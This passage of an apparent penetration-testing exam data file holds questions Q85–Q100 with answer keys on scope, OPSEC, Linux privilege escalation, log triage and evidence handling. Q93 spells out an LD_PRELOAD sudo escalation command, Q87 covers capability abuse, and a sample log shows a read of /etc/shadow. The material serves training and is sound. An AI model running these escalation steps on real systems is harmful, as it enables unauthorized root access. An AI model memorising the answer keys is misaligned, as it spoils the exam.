          commands: {
            nmap:
              "Starting Nmap 7.94 ( https://nmap.org )\n" +
              "Nmap scan report for dev-web-01 (10.10.20.5)\n" +
              "Host is up (0.00042s latency).\n" +
              "PORT    STATE SERVICE VERSION\n" +
              "22/tcp  open  ssh     OpenSSH 8.9p1 (protocol 2.0)\n" +
              "80/tcp  open  http    nginx 1.24.0\n" +
              "443/tcp open  ssl/http nginx 1.24.0\n\n" +
              "Nmap scan report for dev-app-02 (10.10.20.17)\n" +
              "Host is up (0.00038s latency).\n" +
              "PORT     STATE SERVICE VERSION\n" +
              "8080/tcp open  http    Apache Tomcat 9.0.86\n\n" +
              "Nmap scan report for fin-db-01 (10.10.20.200)\n" +
              "Host is up (0.00091s latency).\n" +
              "PORT     STATE SERVICE VERSION\n" +
              "1433/tcp open  ms-sql-s Microsoft SQL Server 2019 15.00.2000\n\n" +
              "Nmap done: 3 hosts up scanned.",
          },
          systems: [
            {
              host: "10.10.20.5",
              user: "operator",
              os: "Ubuntu 22.04 LTS",
              motd: "dev-web-01 — authorized development target (per RoE v2)",
              files: {
                "/home/operator/flag.txt": "rtd{scope_checked_before_touching}\n",
                "/var/www/html/index.html":
                  "<html><body>Nordwind dev portal — maintenance window Fridays 02:00-04:00</body></html>\n",
                "/etc/hostname": "dev-web-01\n",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{scope_checked_before_touching}"],
        explain:
          "The signed RoE grants 10.10.20.0/25 — addresses .1 through .126 — so dev-web-01 (10.10.20.5) and dev-app-02 (10.10.20.17) are in scope and fin-db-01 (10.10.20.200) is production finance, off-limits no matter what the PM's email says. The objective names the development WEB server — nginx on .5 — where /home/operator/flag.txt holds the flag. The casual email widening scope to the /24 is the classic scope-creep trap: only the signed document authorizes, and the discipline of checking it before every packet is the difference between a professional and a liability.",
      },
    },
    // ---- Q86 per-engagement VMs ----
    {
      idx: 86,
      type: "mcq",
      domain: "OPSEC Fundamentals",
      points: 10,
      prompt: "Why does your team standardize on a fresh, dedicated VM (or container) per engagement — and per client?",
      options: [
        "Cross-engagement contamination: credentials, tokens, shell history and browser state from one client must never leak into another's environment, and separate machines also contain any implant you encounter on a target",
        "It is the cheapest option — one shared VM requires more maintenance",
        "Client data is only legally protected when it resides inside a virtual machine",
        "To keep tool versions consistent across all engagements",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A shared operator box accumulates client A's credentials, cookies, known_hosts and loot where client B's target — or an attacker who compromised your box — can reach them. Fresh per-engagement VMs with pre/post snapshots give clean state, containment of any malware you handle, and a tamper-evident record of what happened during the window. Tool consistency (option 4) is a side benefit, not the reason; option 3 confuses legal obligations with where the data happens to sit.",
      },
    },
    // ---- Q87 multi: dangerous capabilities ----
    {
      idx: 87,
      type: "multi",
      domain: "Linux Internals",
      points: 10,
      prompt:
        "`getcap -r / 2>/dev/null` returns five entries. Which three binaries are the privilege-escalation-relevant, high-risk ones?",
      options: [
        "/usr/bin/ping — cap_net_raw (raw sockets for ICMP)",
        "/usr/bin/launcher — cap_setuid (the process may set arbitrary UIDs)",
        "/usr/bin/timeit — cap_chown (may change file ownership)",
        "/usr/bin/dbtool — cap_sys_ptrace (may ptrace any process, including root's)",
        "/usr/sbin/mountvol — cap_sys_admin (mount, namespaces, and much of the 'new root' capability set)",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "cap_setuid is instant root (setuid(0) from the privileged binary or a shell it spawns); cap_sys_ptrace lets you inject into any process, including a root one; cap_sys_admin is the kitchen-sink capability (mount, unshare, bpf — widely called 'the new root'). cap_net_raw on ping is its normal, expected assignment — a finding only when on something unexpected — and cap_chown is real but narrow: it takes file ownership, not privilege. Capability triage is modern SUID-hunting: file capabilities survive where SUID bits are audited away.",
      },
    },
    // ---- Q88 targeted wordlists ----
    {
      idx: 88,
      type: "mcq",
      domain: "Tooling & Methodology",
      points: 10,
      prompt:
        "You are password-auditing a client's AD before a policy change (with their written approval). Which wordlist strategy has the best expected hit rate on corporate passwords?",
      options: [
        "Raw rockyou.txt straight out of the box — 14 million entries beats everything",
        "The English dictionary — users overwhelmingly pick real single words",
        "A pure brute-force mask of 8 characters — completeness beats cleverness",
        "A mutated, company-targeted list built with cewl from their own site and intranet vocabulary (Nordwind, product names) plus standard corporate patterns (SeasonYear!, Company123#) — corporate passwords cluster around employer terms",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Corporate password audits live and die on targeting: employees build passwords from employer names, products, seasons and years, so a cewl-derived list with rule mutations (capitalize, append digits and symbols) cracks a fraction of accounts that raw rockyou misses — and it does so in minutes, not the days a full mask takes. Rockyou still earns its place as a second pass, but the targeted list is the first. The audit's real output is the policy recommendation the hit rate justifies.",
      },
    },
    // ---- Q89 scenario: auth.log triage ----
    {
      idx: 89,
      type: "scenario",
      domain: "Linux Internals",
      points: 20,
      prompt:
        "HANDS-ON — An SSH brute-force window plays out in auth.log. Find the exact moment it succeeded and name the compromised account.",
      scenario: {
        brief:
          "The range's monitoring flagged a burst of SSH failures against web01 just before 03:15 on March 12. The log below covers the window. Review the sequence and identify what the attacker actually achieved.",
        artifacts: [
          {
            name: "auth.log excerpt (web01)",
            body:
              "Mar 12 03:12:44 web01 sshd[2101]: Failed password for invalid user admin from 10.10.7.31 port 51022 ssh2\n" +
              "Mar 12 03:12:51 web01 sshd[2101]: Failed password for invalid user oracle from 10.10.7.31 port 51024 ssh2\n" +
              "Mar 12 03:12:58 web01 sshd[2103]: Failed password for invalid user test from 10.10.7.31 port 51026 ssh2\n" +
              "Mar 12 03:13:04 web01 sshd[2103]: Failed password for root from 10.10.7.31 port 51028 ssh2\n" +
              "Mar 12 03:13:11 web01 sshd[2105]: Failed password for root from 10.10.7.31 port 51030 ssh2\n" +
              "Mar 12 03:13:40 web01 sshd[2107]: Failed password for svc-backup from 10.10.7.31 port 51218 ssh2\n" +
              "Mar 12 03:13:52 web01 sshd[2107]: Failed password for svc-backup from 10.10.7.31 port 51219 ssh2\n" +
              "Mar 12 03:14:07 web01 sshd[2108]: Accepted password for svc-backup from 10.10.7.31 port 51220 ssh2\n" +
              "Mar 12 03:14:07 web01 sshd[2108]: pam_unix(sshd:session): session opened for user svc-backup by (uid=0)\n" +
              "Mar 12 03:15:11 web01 sudo: svc-backup : TTY=pts/0 ; PWD=/home/svc-backup ; USER=root ; COMMAND=/bin/cat /etc/shadow\n",
          },
        ],
        task:
          "The brute force succeeded exactly once. Submit the NAME of the account the attacker successfully authenticated to.",
        format: "The account name only.",
      },
      answer: {
        type: "input",
        accepted: ["svc-backup"],
        explain:
          "Every line until 03:14:07 is 'Failed password', then the single 'Accepted password for svc-backup' — the one success in the window, followed immediately by a session open and, a minute later, a sudo command reading /etc/shadow. The pattern (dictionary users first, root attempts, then a focused few tries against a service account) is classic targeted brute force where the attacker knew valid account names. The account to disable, rotate and audit: svc-backup, and the shadow read at 03:15:11 tells you every credential on that host must be treated as compromised.",
      },
    },
    // ---- Q90 engagement infrastructure ----
    {
      idx: 90,
      type: "mcq",
      domain: "OPSEC Fundamentals",
      points: 10,
      prompt:
        "Why do professional teams front their engagement infrastructure (phishing, payload hosting, C2) with disposable redirectors instead of exposing core servers directly?",
      options: [
        "Redirectors multiply bandwidth for large scans",
        "The long-lived core servers are never directly exposed: blocking, takedown and attribution land on the disposable edge, and the core's real address never appears in client telemetry or logs",
        "Direct connections are dropped by most corporate firewalls, while CDN traffic is always allowed",
        "Regulatory frameworks require a proxy for all testing traffic",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "A redirector (CDN-fronted domain, nginx forwarding box) absorbs the abuse: the client blocks the edge, you stand up a new one, and the expensive-to-rebuild core — with its infrastructure, certificates and implant configurations — stays unknown. The core address appearing in one client log would follow your infrastructure to every future engagement. Options 1 and 3 misstate mechanics (redirectors are about resilience, not bandwidth, and corporate egress policies vary), and option 4 invents a requirement.",
      },
    },
    // ---- Q91 SaaS authorization ----
    {
      idx: 91,
      type: "mcq",
      domain: "Rules of Engagement & Law",
      points: 10,
      prompt:
        "A client asks you to test \"their portal\" — but the portal runs on a third-party SaaS platform the client subscribes to. Who must authorize the testing?",
      options: [
        "The client alone — they pay for the subscription and it is their portal",
        "Your engagement lead — when a client requests SaaS testing, scope is implied",
        "Both: the client authorizes their tenant, data and configuration, but testing the platform itself requires the provider's written permission under their testing policy",
        "No specific authorization — SaaS products are covered by the industry's bug bounty norms",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Authorization follows ownership. The client can absolutely authorize tests of THEIR content, their tenant's configuration and their data flows — but the platform's servers belong to the provider, and major SaaS vendors publish testing policies requiring notification or written approval. Testing beyond the tenant without that approval is unauthorized access to a third party's systems, however friendly the client is. The professional move is to split the engagement: tenant-level testing under the client's signature, platform testing only under the provider's.",
      },
    },
    // ---- Q92 wordlist pipeline ----
    {
      idx: 92,
      type: "mcq",
      domain: "Scripting & Automation",
      points: 10,
      prompt:
        "You have a raw 2M-line wordlist that must be cleaned for a credential audit: remove duplicates, lowercase everything, keep only entries of at least 8 characters. Which pipeline is correct?",
      options: [
        "sort -u wordlist.txt | tr 'A-Z' 'a-z' | awk 'length($0) >= 8'",
        "awk 'length >= 8' wordlist.txt | sort | uniq -c | tr 'A-Z' 'a-z'",
        "tr 'A-Z' 'a-z' < wordlist.txt | sort -u | grep -c .",
        "sort wordlist.txt | uniq -u | awk 'length($0) > 8' | tr 'a-z' 'A-Z'",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Option 0 does all three steps in a defensible order: sort -u dedupes, tr lowercases, and awk filters by line length. Option 1 counts with uniq -c, which prepends occurrence counts — the output is no longer a wordlist — and lowercases only after counting; option 2 ends in grep -c, which prints a COUNT instead of the entries; option 4 uppercases the result, uses > 8 so 8-character entries are silently dropped (off by one against 'at least 8'), and uniq -u keeps only never-repeated lines, a different semantic than deduplication. Pipeline literacy is exactly this: every stage's output shape must feed the next stage.",
      },
    },
    // ---- Q93 sudo env_keep LD_PRELOAD ----
    {
      idx: 93,
      type: "mcq",
      domain: "Linux Internals",
      points: 10,
      prompt:
        "On a target, `sudo -l` reports an allowed binary plus `Defaults env_keep += \"LD_PRELOAD LD_LIBRARY_PATH\"`. The allowed binary is a stock root-owned utility that links libc. What does this combination enable?",
      options: [
        "Nothing — the kernel strips LD_PRELOAD from all privileged processes unconditionally",
        "Only library-path tuning; LD_* variables are inert in a sudo context",
        "Escalation to full root: build a shared object whose constructor runs your code, then execute the allowed binary as `sudo LD_PRELOAD=/tmp/evil.so <binary>` — sudo honors the kept variable and your library loads into the root process",
        "Read access to /etc/shadow only, because LD_PRELOAD implies library-level file disclosure",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "The kernel strips LD_PRELOAD only for setuid binaries — sudo-launched processes are ordinary processes running as root, so if the sudoers policy keeps the variable, your library (with a constructor that setuid(0)s and spawns a shell) loads straight into the root process. This is the canonical env_keep misconfiguration: the fix is env_reset with a strict env_keep allowlist that never includes LD_PRELOAD/LD_LIBRARY_PATH. Any permitted binary that loads libraries — which is nearly all of them — completes the chain.",
      },
    },
    // ---- Q94 SSH host key warning ----
    {
      idx: 94,
      type: "mcq",
      domain: "Applied Cryptography",
      points: 10,
      prompt:
        "Connecting to a range host you have used before, your SSH client prints: `WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! ... Offending ECDSA key in /home/op/.ssh/known_hosts:12`. What does this mean?",
      options: [
        "Your known_hosts file is corrupted and should be deleted wholesale",
        "The host key presented now differs from the one stored — possible MITM or server replacement (or a legitimate reimaging); verify the fingerprint out-of-band before proceeding",
        "Your SSH client is too old for the server's current algorithm suite",
        "The server rotated its user passwords and you must change your own",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "SSH's trust model is first-use plus pinning: known_hosts stores the server's public key, and a mismatch means the entity answering today is not the one you pinned — an on-path attacker, a rebuilt server, or a re-imaged range box. The correct response is verification out-of-band (hash the fingerprint with the admin, or compare via the console) — never reflexively deleting the line, which is exactly what an attacker performing a MITM wants you to do. On engagements this warning also appears when range machines are recycled, which is why range workflows snapshot known_hosts between builds.",
      },
    },
    // ---- Q95 practical: log evidence hunt ----
    {
      idx: 95,
      type: "practical",
      domain: "Reporting & Findings",
      points: 30,
      prompt:
        "PRACTICAL LAB — Engagement wrap-up: one finding is missing its evidence. Hunt the week's web log for the purple-team validation token and cite it.",
      practical: {
        brief:
          "You are closing out the Nordwind range engagement and the evidence checklist shows finding F-03 (scanner recon) is still missing its citation. The purple team planted a validation token in the range's web log: a single HTTP 200 response under /evidence/ from the recon source address. The SOC alert file pins down the source and time window.",
        task:
          "Use the checklist and the IDS alerts to locate the validation request in the nginx access log, and submit the token it carries.",
        format: "rtd{snake_case_words}",
        env: {
          host: "analyst-ws",
          user: "analyst",
          os: "Ubuntu 22.04 LTS",
          motd: "analyst-ws — reporting workstation | evidence due Friday",
          files: {
            "/home/analyst/EVIDENCE-CHECKLIST.md":
              "REPORT EVIDENCE CHECKLIST — engagement wrap-up\n" +
              "=============================================\n" +
              "F-01 SQL injection in search ............. payload log [DONE]\n" +
              "F-02 Directory listing on /backup ........ HTTP transcript [DONE]\n" +
              "F-03 Scanner recon from range box ........ evidence MISSING\n" +
              "\n" +
              "F-03 notes: the purple team planted a validation token for this\n" +
              "finding — a single HTTP 200 response under /evidence/ from the\n" +
              "recon source address (see the IDS alert). Find that request in\n" +
              "this week's nginx access log and cite its token value.\n",
            "/home/analyst/alerts.txt":
              "IDS summary — week of 2025-03-10\n" +
              "  2025-03-14 03:38-03:45 UTC: burst of 404s, user-agent sqlmap,\n" +
              "  source 10.10.5.23 (range recon box). Correlates with F-03.\n",
            "/var/log/nginx/access.log":
              "10.10.1.14 - - [14/Mar/2025:03:37:01 +0000] \"GET / HTTP/1.1\" 200 1043 \"-\" \"Mozilla/5.0 (Windows NT 10.0)\"\n" +
              "10.10.1.14 - - [14/Mar/2025:03:37:20 +0000] \"GET /assets/app.js HTTP/1.1\" 200 88112 \"-\" \"Mozilla/5.0 (Windows NT 10.0)\"\n" +
              "10.10.5.23 - - [14/Mar/2025:03:38:41 +0000] \"GET /item.php?id=1%27 HTTP/1.1\" 404 153 \"-\" \"sqlmap/1.8.2#stable (http://sqlmap.org)\"\n" +
              "10.10.5.23 - - [14/Mar/2025:03:38:44 +0000] \"GET /wp-login.php HTTP/1.1\" 404 153 \"-\" \"sqlmap/1.8.2#stable (http://sqlmap.org)\"\n" +
              "10.10.5.23 - - [14/Mar/2025:03:38:52 +0000] \"GET /admin/config.php HTTP/1.1\" 404 153 \"-\" \"sqlmap/1.8.2#stable (http://sqlmap.org)\"\n" +
              "10.10.1.30 - - [14/Mar/2025:03:39:03 +0000] \"GET /products?page=2 HTTP/1.1\" 200 2048 \"-\" \"Mozilla/5.0 (Macintosh)\"\n" +
              "10.10.5.23 - - [14/Mar/2025:03:40:12 +0000] \"GET /.git/config HTTP/1.1\" 404 153 \"-\" \"sqlmap/1.8.2#stable (http://sqlmap.org)\"\n" +
              "10.10.5.23 - - [14/Mar/2025:03:41:09 +0000] \"GET /evidence/validate?ref=F-03&token=rtd{loggrep_finds_the_evidence} HTTP/1.1\" 200 31 \"-\" \"python-requests/2.31.0\"\n" +
              "10.10.1.44 - - [14/Mar/2025:03:42:15 +0000] \"GET /api/status HTTP/1.1\" 200 90 \"-\" \"curl/8.5.0\"\n" +
              "10.10.1.14 - - [14/Mar/2025:03:43:02 +0000] \"GET / HTTP/1.1\" 200 1043 \"-\" \"Mozilla/5.0 (Windows NT 10.0)\"\n" +
              "10.10.1.30 - - [14/Mar/2025:03:44:11 +0000] \"GET /products?page=3 HTTP/1.1\" 200 2048 \"-\" \"Mozilla/5.0 (Macintosh)\"\n" +
              "10.10.1.44 - - [14/Mar/2025:03:45:40 +0000] \"GET /api/status HTTP/1.1\" 200 90 \"-\" \"curl/8.5.0\"\n",
            "/home/analyst/report-draft.md":
              "# Nordwind range engagement — draft report\n\n" +
              "## F-03 Unauthenticated scanner recon\n" +
              "- source: 10.10.5.23 (range recon box)\n" +
              "- evidence: [TO BE CITED]\n",
            "/home/analyst/README.md":
              "reporting workstation\n" +
              "- logs for the week are under /var/log/\n" +
              "- grep is your friend; cite exact log lines in findings\n",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{loggrep_finds_the_evidence}"],
        explain:
          "The IDS alert gives source (10.10.5.23) and window (03:38-03:45); grepping the access log for that source surfaces the sqlmap burst and, at 03:41:09, the single 200 under /evidence/ carrying the validation token for F-03 — the purple team's proof that the recon event is attributable and reportable. The citation writes itself: log file, line, timestamp, source, token. This is evidence work in miniature: start from the alert, correlate the log, cite the exact record rather than a screenshot of it.",
      },
    },
    // ---- Q96 methodology ordering ----
    {
      idx: 96,
      type: "mcq",
      domain: "Tooling & Methodology",
      points: 10,
      prompt:
        "After the scope is signed, which ordering reflects a standard professional methodology (PTES-style)?",
      options: [
        "Exploit first and enumerate later — unexpected access yields more findings than preparation",
        "Report first to set client expectations, then test, then close with an addendum",
        "Intelligence gathering and threat modeling, then vulnerability analysis, then exploitation, then post-exploitation, then reporting — each phase feeding the next",
        "Automated scan, manual review, automated retest, invoice",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "The classic flow exists because each phase de-risks the next: intelligence narrows the attack surface, threat modeling decides what matters, analysis targets the validation work, exploitation proves the analysis, and post-exploitation measures real impact — all of which the report then communicates. Option 1's 'exploit first' wastes window time on unscoped guesswork and burns OPSEC; option 4 is scanner-as-a-service, not a methodology. The phases overlap in practice, but the ordering discipline is what separates a professional engagement from a scan-and-run.",
      },
    },
    // ---- Q97 multi: operator OPSEC ----
    {
      idx: 97,
      type: "multi",
      domain: "OPSEC Fundamentals",
      points: 10,
      prompt: "Which three of these are standing OPSEC practices for a professional operator?",
      options: [
        "A fresh, dedicated environment per engagement with snapshots taken before and after the window",
        "Reusing credentials captured from one client against another client's systems to test password-sharing habits",
        "Encrypting all engagement artifacts — loot, logs, evidence — at rest, with the keys held by the engagement lead",
        "Rate-limited, windowed scanning with activity coordinated to the client's notification channel so the SOC can deconflict",
        "Discussing engagement details in public community channels for fast peer review",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "Per-engagement environments prevent cross-client contamination, encryption at rest protects the client's data when your laptop is the one that gets stolen, and coordinated, windowed scanning keeps the SOC from mistaking you for an attacker (or vice versa — deconfliction protects both sides). Option 2 is a textbook unauthorized access: credentials from client A authorize nothing at client B. Option 5 leaks engagement details — including client identity — to anyone listening; peer review happens through your organization's own channels.",
      },
    },
    // ---- Q98 SYN scan vs app logs ----
    {
      idx: 98,
      type: "mcq",
      domain: "Networking & Protocols",
      points: 10,
      prompt:
        "During a debrief, a client asks why your SYN scan of port 22 left nothing in their sshd logs while a previous consultant's connect scan filled pages of them. What is the technical answer?",
      options: [
        "With -sS the kernel completes the SYN-ACK handling and receives the scanner's RST — sshd never sees a completed connection; -sT finishes the three-way handshake, so sshd (and every application) logs the connection and its teardown",
        "SYN scan packets are smaller than the MTU, so they bypass the server's logging hooks",
        "SYN scans target a different port range that sshd does not monitor by default",
        "Connect scans run with root privileges, and root-level connections are logged more verbosely",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A SYN scan's handshake is handled in the kernel: the target's stack answers SYN with SYN-ACK, the scanner responds RST, and the connection never reaches userspace — no accept(), no sshd log line. A connect scan (-sT) completes the handshake, the daemon accepts a real connection (sshd logs 'Did not receive identification string' or similar) and every application-level sensor sees it. That is exactly the OPSEC tradeoff: -sS is quieter in application logs, -sT is the only thing that works through SOCKS pivots — knowing which to use when is fundamentals.",
      },
    },
    // ---- Q99 scenario: PII in evidence ----
    {
      idx: 99,
      type: "scenario",
      domain: "Rules of Engagement & Law",
      points: 20,
      prompt:
        "HANDS-ON — The client's legal team requests your raw evidence, which contains employee personal data. Handle it correctly.",
      scenario: {
        brief:
          "During the engagement you extracted a user table to prove an IDOR finding. The client's legal counsel has now requested the raw evidence archive for an internal investigation. Your engagement log and the request are below.",
        artifacts: [
          {
            name: "engagement log (excerpt)",
            body:
              "Day 3, 14:22 UTC — IDOR PoC on /api/v1/users/1041\n" +
              "  extracted user table: 2,140 rows (name, work email, phone)\n" +
              "  purpose: demonstrate unauthorized access severity\n" +
              "  stored: encrypted evidence vault, engagement scope F-07\n" +
              "  no other personal data accessed or retained\n",
          },
          {
            name: "request from legal counsel",
            body:
              "From: legal@nordwind.example\n" +
              "Subject: evidence request — incident follow-up\n\n" +
              "Our DPO requires the raw evidence archive for the IDOR finding,\n" +
              "including the extracted user table, as part of the breach\n" +
              "assessment. Please confirm how the personal data was handled,\n" +
              "how it will be transferred, and when it will be destroyed.\n",
          },
        ],
        task:
          "Choose the correct way to fulfill the request.",
        format: "Pick the professionally and legally correct option.",
      },
      options: [
        "Email the full user table as a zip — the client owns the data, so no special handling is required",
        "Include the full PII table in the report appendix, since the finding's severity depends on it",
        "Refuse to share anything — evidence containing PII can never be returned to the client",
        "Deliver per the contract's data-handling clause: minimize and redact where the finding does not require full rows (the PoC evidence needs a few representative records, not 2,140), transfer via the approved encrypted channel with documented chain of custody, and confirm destruction of your copies after the client accepts the report",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Three principles in sequence: data minimization (the IDOR is proven by a handful of representative records — hauling the whole table around creates risk the finding does not require), secure transfer with custody documentation (encrypted channel per the contract, not email), and verified destruction on both sides after acceptance. Option 1 ignores every one of those; option 2 publishes PII into a document with a wide internal readership; option 3 overcorrects — the client is the data controller and is entitled to their evidence, handled properly. The DPO's three questions map exactly to the three answers.",
      },
    },
    // ---- Q100 the retest ----
    {
      idx: 100,
      type: "mcq",
      domain: "Reporting & Findings",
      points: 10,
      prompt:
        "Six weeks after report delivery, the client has remediated the top findings and asks for a \"quick retest\". What should a professional retest cover?",
      options: [
        "The full original engagement again at full depth — anything less shortchanges the client",
        "A brand-new scan with different tools, to eliminate the possibility that the original findings were tool artifacts",
        "Only the systems that changed since the report, treating everything else as unchanged",
        "Verifying the specific remediated findings using the original PoCs where safe — each re-tested, each result recorded, and a short verification report updating every finding's status",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "A retest is a verification exercise, not a re-engagement: re-run the original proof-of-concepts against the remediated findings, confirm fixed/not-fixed/partially-fixed, and issue a short addendum that updates each status — that is the document the client's auditors will actually use. Full re-engagement (option 1) wastes their budget on known answer; different tools (option 2) test the tools, not the fix; and option 3 assumes unchanged systems stay secure, which no change-management process guarantees. The exam closes here for a reason: the cycle ends with verified remediation, not with the report PDF.",
      },
    },
  ],
};
